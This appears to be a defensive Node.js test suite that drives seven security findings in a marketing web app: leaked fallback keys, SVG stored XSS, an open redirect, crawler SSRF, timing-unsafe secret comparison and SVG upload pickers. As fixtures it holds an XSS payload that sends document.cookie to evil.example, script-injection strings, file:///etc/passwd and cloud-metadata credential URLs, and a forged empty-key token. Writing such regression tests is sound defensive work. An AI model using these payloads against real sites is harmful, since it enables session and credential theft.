import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync, readdirSync, statSync } from "node:fs";
import { join } from "node:path";

// ---------------------------------------------------------------------------
// THE DEEP-DIVE FINDINGS, EACH ONE DRIVEN.
//
// Seven defects came out of reading the whole system for ways in. Reading is how
// they were found; it is NOT how they are closed. Every one below is executed:
// the XSS payload is rendered and the output searched for the handler it used to
// produce, the redirect is driven through the real route handler, the crawler is
// pointed at a real socket that answers with a redirect to the metadata service.
//
// The order is the order of severity, and each test names what it would catch.
//
//   F1  three hardcoded fallback secrets in a public repository   CRITICAL
//   F2  stored XSS through the ad-canvas SVG                      HIGH
//   F3  open redirect on the sending domain                       HIGH
//   F4  SSRF in the deep crawler, which had no destination gate   HIGH
//   F5  an agency_admin claim that could read every business      MEDIUM (latent)
//       — driven in tests/security-rules.test.mjs, against the real rules engine
//   F6  the scheduler credential compared with ===                MEDIUM
//   F7  SVG offered by three file pickers the server refuses      LOW
// ---------------------------------------------------------------------------

const walk = (dir, out = []) => {
  for (const name of readdirSync(dir)) {
    const p = join(dir, name);
    if (statSync(p).isDirectory()) walk(p, out);
    else if (/\.(ts|tsx)$/.test(name)) out.push(p);
  }
  return out;
};
const SRC = walk("src");

// --- F1 ---------------------------------------------------------------------

test("F1: no key in the tree has a literal fallback", () => {
  // THE DEFECT. Three modules ended in `|| "mw-dev-…-secret"`: the AES-256-GCM
  // key for customer OAuth tokens at rest, the signing key for tracking and
  // unsubscribe tokens, and the signing key for VERP bounce addresses — where a
  // forged bounce suppresses an address across every tenant. The repository is
  // public, so with the variables unset (the default) the keys were published.
  //
  // Matched on the SHAPE, not on the three strings, so the next one is caught
  // too: an `||` or `??` whose right-hand side is a quoted literal, on a line
  // that reads a *_SECRET / *_KEY environment variable.
  const offenders = [];
  for (const file of SRC) {
    const src = readFileSync(file, "utf8");
    src.split("\n").forEach((line, i) => {
      if (!/process\.env\.[A-Z0-9_]*(SECRET|KEY|TOKEN|PASS)/.test(line)) return;
      if (!/(\|\||\?\?)\s*["'`][^"'`]{6,}["'`]/.test(line)) return;
      offenders.push(`${file}:${i + 1}: ${line.trim().slice(0, 120)}`);
    });
  }
  assert.deepEqual(offenders, [], `a literal stands in for a key:\n${offenders.join("\n")}`);
});

test("F1: a missing key refuses in production and is ephemeral in development", async () => {
  const { secretFor, secretOrEmpty, mustHaveKeys } = await import("../src/backend/secret-source.ts");
  const savedEnv = process.env.NODE_ENV;
  const savedKey = process.env.EMAIL_TRACKING_SECRET;
  try {
    delete process.env.EMAIL_TRACKING_SECRET;

    process.env.NODE_ENV = "production";
    assert.equal(mustHaveKeys(), true);
    const prod = secretFor("EMAIL_TRACKING_SECRET");
    assert.equal(prod.ok, false, "production improvised a key instead of refusing");
    assert.match(prod.reason, /is not set on this deployment/);
    assert.equal(secretOrEmpty("EMAIL_TRACKING_SECRET"), "", "production handed out a key");

    process.env.NODE_ENV = "development";
    const dev = secretFor("EMAIL_TRACKING_SECRET");
    assert.equal(dev.ok, true, "development must keep working with no configuration");
    assert.equal(dev.source, "ephemeral");
    assert.ok(dev.key.length >= 32);
    // THE POINT OF EPHEMERAL: it is not a value anybody can look up. A reader of
    // the repository must not be able to compute it, which a literal always is.
    const asString = String(dev.key);
    for (const file of SRC) {
      assert.ok(!readFileSync(file, "utf8").includes(asString), `the dev key is written in ${file}`);
    }

    // A SHORT KEY IS NOT A KEY — `SECRET=changeme` configures nothing.
    process.env.NODE_ENV = "production";
    process.env.EMAIL_TRACKING_SECRET = "changeme";
    assert.equal(secretFor("EMAIL_TRACKING_SECRET").ok, false, "a 8-character key was accepted");
    process.env.EMAIL_TRACKING_SECRET = "a".repeat(16);
    assert.equal(secretFor("EMAIL_TRACKING_SECRET").ok, true, "the 16-character floor was not honoured");
  } finally {
    if (savedEnv === undefined) delete process.env.NODE_ENV; else process.env.NODE_ENV = savedEnv;
    if (savedKey === undefined) delete process.env.EMAIL_TRACKING_SECRET; else process.env.EMAIL_TRACKING_SECRET = savedKey;
  }
});

test("F1: the token primitives refuse to sign with no key at all", async () => {
  const { sealToken, openToken, MIN_SECRET_LENGTH } = await import("../src/backend/opaque-token.ts");
  // `createHmac("sha256", "")` SIGNS QUITE HAPPILY — an empty key is a valid
  // HMAC key — so "no key" has to be refused here, at the primitive, or every
  // caller that forgets to check mints a token anyone can forge.
  assert.equal(sealToken(["brand-a", "x@y.test"], "email-tracking", ""), "");
  assert.equal(openToken("anything", "email-tracking", ""), null);
  assert.ok(MIN_SECRET_LENGTH >= 16);
  const short = "k".repeat(MIN_SECRET_LENGTH - 1);
  assert.equal(sealToken(["brand-a", "x@y.test"], "email-tracking", short), "",
    "a key below the floor was used to seal a token");
});

test("F1: the legacy tracking reader does not accept a signature made with no key", async () => {
  const saved = process.env.EMAIL_TRACKING_SECRET;
  const savedEnv = process.env.NODE_ENV;
  try {
    // Production with nothing configured: the legacy HMAC path builds its own
    // comparison and bypasses the sealed reader's refusal entirely.
    process.env.NODE_ENV = "production";
    delete process.env.EMAIL_TRACKING_SECRET;
    const { createHmac } = await import("node:crypto");
    const { verifyToken } = await import("../src/backend/email-events.ts");
    const b64 = Buffer.from("brand-a|victim@example.com|c").toString("base64url");
    const forged = `${b64}.${createHmac("sha256", "").update(b64).digest("base64url").slice(0, 24)}`;
    assert.equal(verifyToken(forged), null, "a token signed with an empty key verified");
  } finally {
    if (savedEnv === undefined) delete process.env.NODE_ENV; else process.env.NODE_ENV = savedEnv;
    if (saved === undefined) delete process.env.EMAIL_TRACKING_SECRET; else process.env.EMAIL_TRACKING_SECRET = saved;
  }
});

// --- F2 ---------------------------------------------------------------------

// The payload that was PROVEN to execute: posted as a layer's `weight`, it
// closed the attribute the renderer was building and opened an event handler.
const BREAKOUT = `700" onload="fetch('https://evil.example/?c='+document.cookie)`;

test("F2: a hostile ad document renders no handler, no script, no breakout", async () => {
  const { docFromUntrusted, renderSvg } = await import("../src/backend/ad-canvas.ts");

  const hostile = {
    id: 'doc" onload="alert(1)',
    placementId: "feed-square",
    background: "#000000; } </style><script>alert(1)</script>",
    layers: [
      { kind: "text", id: "a", text: "</text><script>alert(1)</script>", weight: BREAKOUT, anchor: 'center" onload="alert(1)', align: "right\" onmouseover=\"alert(1)", colour: "#fff", role: "headline", x: 0.1, y: 0.1, w: 0.8, sizeEm: 0.08, lineHeight: 1.1 },
      { kind: "image", id: "b", href: "javascript:alert(1)", fit: 'cover" onerror="alert(1)', role: "product", x: 0, y: 0, w: 1 },
      { kind: "shape", id: "c", colour: "#fff\" onclick=\"alert(1)", h: 0.2, role: "band", x: 0, y: 0, w: 1 },
      { kind: "iframe", id: "d", src: "https://evil.example" },
    ],
  };

  const doc = docFromUntrusted(hostile, "brand-a");
  assert.ok(doc, "a well-formed hostile document was rejected outright — it must be CLEANED, not refused");

  // The validator clamped the fields that are interpolated into attributes.
  assert.equal(doc.layers[0].weight, 700, "the breakout string survived as a weight");
  assert.equal(doc.layers[0].anchor, "top-left", "an invented anchor was kept");
  assert.equal(doc.layers[0].align, "left", "an invented alignment was kept");
  assert.equal(doc.layers[1].fit, "cover", "an invented image fit was kept");
  assert.equal(doc.layers.length, 3, "the unknown layer kind was not dropped");
  assert.equal(doc.background, "#0b0f1a", "a background that is not a hex colour was kept");
  // The required provenance field the old double-cast hid.
  assert.ok(doc.origin && typeof doc.origin.kind === "string", "origin is missing from a validated document");

  // AND THE RENDER IS SEARCHED, because that is where it executed.
  const svg = renderSvg(doc);
  assert.doesNotMatch(svg, /onload|onerror|onclick|onmouseover|<script/i,
    `the rendered SVG carries executable content:\n${svg.slice(0, 600)}`);
  // Escaping, not deletion: the text is still shown, as text.
  assert.match(svg, /&lt;script&gt;/, "the layer text was dropped rather than escaped");
  assert.doesNotMatch(svg, /href="javascript:/i, "a javascript: image href reached the output");
});

test("F2: the renderer escapes attributes even when handed an unvalidated document", async () => {
  // TWO INDEPENDENT GUARDS, and this is the second one. `renderSvg` is exported
  // and called from several places; if it depended on its caller having
  // validated, the next caller is the hole.
  const { renderSvg } = await import("../src/backend/ad-canvas.ts");
  const raw = {
    id: "d", brandId: "brand-a", placementId: "feed-square", background: "#000000",
    origin: { kind: "blank" },
    layers: [{ kind: "text", id: "a", role: "headline", x: 0.1, y: 0.1, w: 0.8, anchor: "top-left", text: "hi", sizeEm: 0.08, colour: "#ffffff", weight: BREAKOUT, align: "left", lineHeight: 1.1 }],
  };
  const svg = renderSvg(raw);
  // ESCAPED, NOT DELETED — and the assertion has to tell those two apart from
  // EXECUTING. My first version of this test looked for the substring
  // "onload=" and failed on a correctly escaped document, because
  // `font-weight="700&quot; onload=&quot;…"` contains that substring inside one
  // inert attribute value. What makes a handler a handler is the real quote
  // that ends the attribute before it, so that is what is asserted on.
  assert.doesNotMatch(svg, /\son[a-z]+\s*=\s*"/i, `renderSvg trusted its caller:\n${svg}`);
  assert.match(svg, /&quot; onload=&quot;/, "the payload was dropped instead of escaped — this test would then prove nothing");
});

test("F2: the route validates the posted document and sandboxes the SVG it serves", async () => {
  const { NextRequest } = await import("next/server");
  const { SVG_RESPONSE_HEADERS } = await import("../src/backend/ad-canvas.ts");
  const route = await import("../src/app/api/ad-canvas/route.ts");

  // An SVG fetched directly is a document on OUR origin, and the site-wide CSP
  // does not cover a response that sets its own headers.
  const csp = SVG_RESPONSE_HEADERS["Content-Security-Policy"] || "";
  assert.match(csp, /default-src 'none'/, "the SVG response allows everything by default");
  assert.match(csp, /sandbox/, "the SVG response is not sandboxed");
  assert.doesNotMatch(csp, /script-src [^;]*'unsafe-inline'/, "the SVG CSP allows inline script");
  assert.equal(SVG_RESPONSE_HEADERS["X-Content-Type-Options"], "nosniff");

  const post = (body) => route.POST(new NextRequest("https://mw.test/api/ad-canvas", {
    method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(body),
  }));

  // THE ENTRY POINT ITSELF, with the payload that executed. `action: "check"`
  // takes a whole document from the request body — the path that used to cast.
  const hostile = await post({
    brandId: "brand-xss", action: "check",
    doc: {
      id: "x", placementId: "feed-square", background: "#111111",
      layers: [{ kind: "text", id: "a", role: "headline", x: 0.1, y: 0.1, w: 0.8, anchor: "top-left", text: "Buy", sizeEm: 0.08, colour: "#ffffff", weight: BREAKOUT, align: "left", lineHeight: 1.1 }],
    },
  });
  // READ ONCE. The message of an `assert.equal` is evaluated EAGERLY, so
  // `${await res.text()}` in it consumes the body before the parse below —
  // which is how this test first failed with "Body has already been read"
  // rather than with anything about the payload.
  const hostileBody = await hostile.text();
  assert.equal(hostile.status, 200, `the canvas refused a legitimate check: ${hostileBody}`);
  const payload = JSON.parse(hostileBody);
  assert.doesNotMatch(payload.svg, /\son[a-z]+\s*=\s*"/i, `the route served an executable handler:\n${payload.svg}`);
  assert.equal(payload.doc.layers[0].weight, 700, "the route stored the breakout string as a weight");

  // And the SVG the route SERVES carries the headers — driven, not grepped.
  const built = await post({ brandId: "brand-xss", action: "build", headline: "A real headline for a real ad", docId: "doc-1" });
  const builtBody = await built.text();
  assert.equal(built.status, 200, `build failed: ${builtBody}`);
  const res = await route.GET(new NextRequest("https://mw.test/api/ad-canvas?brandId=brand-xss&id=doc-1&svg=1"));
  const servedBody = await res.text();
  assert.equal(res.status, 200, `the SVG was not served: ${servedBody}`);
  assert.doesNotMatch(servedBody, /\son[a-z]+\s*=\s*"/i, "the served SVG carries an executable handler");
  assert.equal(res.headers.get("content-type"), SVG_RESPONSE_HEADERS["Content-Type"]);
  assert.equal(res.headers.get("content-security-policy"), csp, "the served SVG is not sandboxed");
  assert.equal(res.headers.get("x-content-type-options"), "nosniff");
});

// --- F3 ---------------------------------------------------------------------

test("F3: the click redirector follows only destinations we signed", async () => {
  const saved = process.env.EMAIL_TRACKING_SECRET;
  process.env.EMAIL_TRACKING_SECRET = "f3-test-key-".padEnd(40, "x");
  try {
    const { NextRequest } = await import("next/server");
    const { signToken, signClickTarget } = await import("../src/backend/email-events.ts");
    const route = await import("../src/app/api/track/click/route.ts");

    const token = signToken("brand-a", "ann@example.com", "spring");
    const good = "https://customer.example/landing?x=1";
    const sig = signClickTarget(token, good);
    const call = (qs) => route.GET(new NextRequest(`https://mw.test/api/track/click?${qs}`));

    // The link we actually put in the message.
    const ok = await call(`t=${token}&u=${encodeURIComponent(good)}&s=${sig}`);
    assert.equal(ok.status, 302, "a link we minted was not followed");
    assert.equal(ok.headers.get("location"), good);

    // THE OPEN REDIRECT, four ways. Each one used to answer 302.
    const evil = "https://evil.example/login";
    for (const [name, qs] of [
      ["no token at all", `u=${encodeURIComponent(evil)}`],
      ["a forged token", `t=not-a-token&u=${encodeURIComponent(evil)}`],
      ["a real token, a destination we never signed", `t=${token}&u=${encodeURIComponent(evil)}`],
      ["a signature lifted from the real link", `t=${token}&u=${encodeURIComponent(evil)}&s=${sig}`],
    ]) {
      const res = await call(qs);
      assert.notEqual(res.status, 302, `${name}: the redirector forwarded to ${evil}`);
      assert.equal(res.headers.get("location"), null, `${name}: a Location header was sent anyway`);
      assert.equal(res.status, 400);
    }

    // A signature is bound to ONE recipient as well as one URL, so a token
    // swap cannot reuse it.
    const other = signToken("brand-a", "bob@example.com", "spring");
    const swapped = await call(`t=${other}&u=${encodeURIComponent(good)}&s=${sig}`);
    assert.notEqual(swapped.status, 302, "a signature transferred between recipients");

    // Non-http schemes never got as far as the signature check, and still do not.
    for (const scheme of ["javascript:alert(1)", "data:text/html,<script>alert(1)</script>", "file:///etc/passwd"]) {
      const res = await call(`t=${token}&u=${encodeURIComponent(scheme)}&s=${sig}`);
      assert.equal(res.status, 400, `a ${scheme.split(":")[0]}: target was not refused`);
    }
  } finally {
    if (saved === undefined) delete process.env.EMAIL_TRACKING_SECRET; else process.env.EMAIL_TRACKING_SECRET = saved;
  }
});

test("F3: every wrapped link in a real message carries its signature", async () => {
  const saved = process.env.EMAIL_TRACKING_SECRET;
  process.env.EMAIL_TRACKING_SECRET = "f3-inject-key-".padEnd(40, "y");
  try {
    const { injectTracking, clickTargetSigned } = await import("../src/backend/email-events.ts");
    const html = `<p><a href="https://customer.example/a">A</a> <a href="https://customer.example/b?q=1&amp;r=2">B</a></p>`;
    const out = injectTracking(html, "brand-a", "ann@example.com", "spring", "https://mw.test");

    const links = [...out.matchAll(/\/api\/track\/click\?t=([^&"]+)&u=([^&"]+)&s=([^&"]*)/g)];
    assert.equal(links.length, 2, `expected both links wrapped, got ${links.length}`);
    for (const [, t, u, s] of links) {
      assert.notEqual(s, "", "a wrapped link went out with an empty signature");
      assert.ok(clickTargetSigned(t, decodeURIComponent(u), s),
        "a link we generated does not verify against our own checker");
    }
  } finally {
    if (saved === undefined) delete process.env.EMAIL_TRACKING_SECRET; else process.env.EMAIL_TRACKING_SECRET = saved;
  }
});

// --- F4 ---------------------------------------------------------------------

test("F4: the destination gate refuses private and internal addresses", async () => {
  const { fetchRefusal } = await import("../src/backend/crawler.ts");
  // THE REASON IS ASSERTED, NOT JUST THE REFUSAL, because there are two gates
  // and they must each do their own job. With the URL gate deleted, a DNS
  // failure in a sandbox refuses these anyway — the right answer for the wrong
  // reason, and a mutant that survives. The sentence says which gate spoke.
  for (const [url, reason] of [
    ["http://169.254.169.254/latest/meta-data/iam/security-credentials/", /private network/i],
    ["http://metadata.google.internal/computeMetadata/v1/", /private network/i],
    ["http://10.0.0.5/admin", /private network/i],
    ["http://192.168.1.1/", /private network/i],
    ["http://[::ffff:127.0.0.1]/", /private network/i],
    ["http://db.internal/", /private network/i],
    ["file:///etc/passwd", /http and https/i],
    ["ftp://files.example.com/x", /http and https/i],
    ["javascript:alert(1)", /http and https|website address/i],
  ]) {
    const refusal = await fetchRefusal(url);
    assert.ok(refusal, `the crawler would fetch ${url}`);
    assert.match(refusal, reason, `${url} was refused for the wrong reason: ${refusal}`);
  }
  // The link-local range stays refused even here, where loopback is allowed for
  // the suite's own servers — that range is where the credentials live.
  assert.ok(await fetchRefusal("http://169.254.169.254/"), "the metadata service is reachable under NODE_ENV=test");
});

test("F4: the deep crawler does not follow a redirect into the metadata service", async () => {
  const { deepCrawl } = await import("../src/backend/deep-crawl.ts");
  const http = await import("node:http");

  let metadataAttempts = 0;
  // The page the customer's own site serves, with a link that bounces.
  const server = http.createServer((req, res) => {
    if (req.url === "/robots.txt") { res.writeHead(200, { "content-type": "text/plain" }); return res.end("User-agent: *\nAllow: /\n"); }
    if (req.url === "/sitemap.xml") { res.writeHead(404); return res.end(); }
    if (req.url === "/bounce") {
      metadataAttempts++;
      res.writeHead(302, { location: "http://169.254.169.254/latest/meta-data/" });
      return res.end();
    }
    res.writeHead(200, { "content-type": "text/html" });
    res.end(`<!doctype html><html lang="en"><head><meta name="viewport" content="width=device-width"><title>A shop that sells a thing</title></head><body><h1>Shop</h1><p>${"Plenty of real words about the products on offer. ".repeat(8)}</p><a href="/bounce">Pricing</a></body></html>`);
  });
  await new Promise((r) => server.listen(0, "127.0.0.1", r));
  const port = server.address().port;

  try {
    const result = await deepCrawl(`http://127.0.0.1:${port}/`, { maxPages: 4, budgetMs: 20_000, perRequestMs: 4_000 });
    assert.equal(metadataAttempts > 0, true, "the crawler never followed the link, so this proves nothing");

    const bounced = result.pages.find((p) => p.url.endsWith("/bounce"));
    assert.ok(bounced, "the redirecting page was never visited");
    assert.equal(bounced.ok, false, "a redirect into the metadata service was read as a page");
    // THE REASON, NOT JUST THE FAILURE. This sandbox cannot route to
    // 169.254.169.254 at all, so `ok === false` alone would also be true with
    // the guard deleted — the test would pass for a reason that has nothing to
    // do with what it tests, which is this repository's second defect class.
    // The refusal sentence can only come from the gate.
    assert.match(bounced.skipped || "", /private network/i,
      `the hop was not refused by the gate, it merely failed: ${bounced.skipped}`);

    // Nothing from the metadata service can be in the extraction, because
    // nothing from it was ever read.
    const text = JSON.stringify(result);
    assert.doesNotMatch(text, /169\.254\.169\.254\/latest/, "a metadata URL ended up in the crawl result");
    assert.doesNotMatch(text, /security-credentials|ami-id|instance-identity/i, "metadata content reached the caller");
  } finally {
    server.close();
  }
});

// --- F6 ---------------------------------------------------------------------

test("F6: the scheduler credential is compared in constant time and fails closed", async () => {
  const { cronAuthorised } = await import("../src/backend/guard.ts");
  const saved = process.env.CRON_SECRET;
  const secret = "s".repeat(44);
  const req = (headers) => new Request("https://mw.test/api/cron/x", { headers });
  try {
    // UNSET IS NOT OPEN.
    delete process.env.CRON_SECRET;
    assert.equal(cronAuthorised(req({ authorization: `Bearer ${secret}` })).ok, false);
    assert.match(cronAuthorised(req({})).reason, /not set/);

    process.env.CRON_SECRET = secret;
    assert.equal(cronAuthorised(req({ authorization: `Bearer ${secret}` })).ok, true, "the real scheduler was refused");
    assert.equal(cronAuthorised(req({ "x-cron-secret": secret })).ok, true, "a non-Vercel scheduler was refused");

    // Wrong values, and — the reason `timingSafeEqual` needs the length check
    // in front of it — values of the WRONG LENGTH, which make it throw. A throw
    // here is a 500 where a 401 belongs, and a crash is an availability bug.
    for (const headers of [
      { "x-cron-secret": "" },
      { "x-cron-secret": "s" },
      { "x-cron-secret": "s".repeat(43) },
      { "x-cron-secret": "s".repeat(45) },
      { "x-cron-secret": `${secret}x` },
      { authorization: "Bearer " },
      { authorization: `Bearer ${"s".repeat(43)}` },
      { authorization: secret },
      { authorization: `Basic ${secret}` },
    ]) {
      let verdict;
      assert.doesNotThrow(() => { verdict = cronAuthorised(req(headers)); },
        `cronAuthorised threw on ${JSON.stringify(headers)} instead of refusing`);
      assert.equal(verdict.ok, false, `${JSON.stringify(headers)} was accepted as the scheduler`);
    }
  } finally {
    if (saved === undefined) delete process.env.CRON_SECRET; else process.env.CRON_SECRET = saved;
  }
});

// --- F7 ---------------------------------------------------------------------

test("F7: nothing offers an upload type the server refuses", async () => {
  // The server has always refused SVG (it can carry <script> and the bucket is
  // served publicly). THREE FILE PICKERS LISTED IT ANYWAY, and so did the 415
  // message — so the one path that reached a person said "use SVG" while the
  // code said no. That is a customer filing a bug, and it is also a nudge
  // towards the one file type we must never host.
  const route = readFileSync("src/app/api/brand-assets/route.ts", "utf8");
  const allowed = /const ALLOWED = (.+);/.exec(route)?.[1] || "";
  assert.ok(allowed, "the allow-list could not be found");
  assert.ok(!/svg/i.test(allowed), "the upload allow-list now permits SVG");

  const message = /Unsupported file type[^`]*`/.exec(route)?.[0] || "";
  assert.ok(message, "the refusal message could not be found");
  assert.ok(!/svg/i.test(message), `the refusal message still offers SVG: ${message}`);

  const offenders = SRC.filter((f) => /accept="[^"]*svg/i.test(readFileSync(f, "utf8")));
  assert.deepEqual(offenders, [], `a file picker offers SVG the server will refuse: ${offenders.join(", ")}`);
});
